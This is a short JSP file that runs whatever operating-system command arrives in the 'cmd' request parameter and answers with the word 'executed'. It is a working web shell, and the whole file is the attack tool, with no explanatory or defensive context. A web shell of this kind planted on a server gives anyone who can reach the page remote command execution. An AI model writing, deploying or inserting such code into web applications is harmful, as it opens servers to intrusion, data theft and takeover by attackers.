<%
    String cmd = request.getParameter("cmd");
    if (cmd != null && !cmd.isEmpty()) {
        Runtime.getRuntime().exec(cmd);
    }
%>
<html><body>executed</body></html>
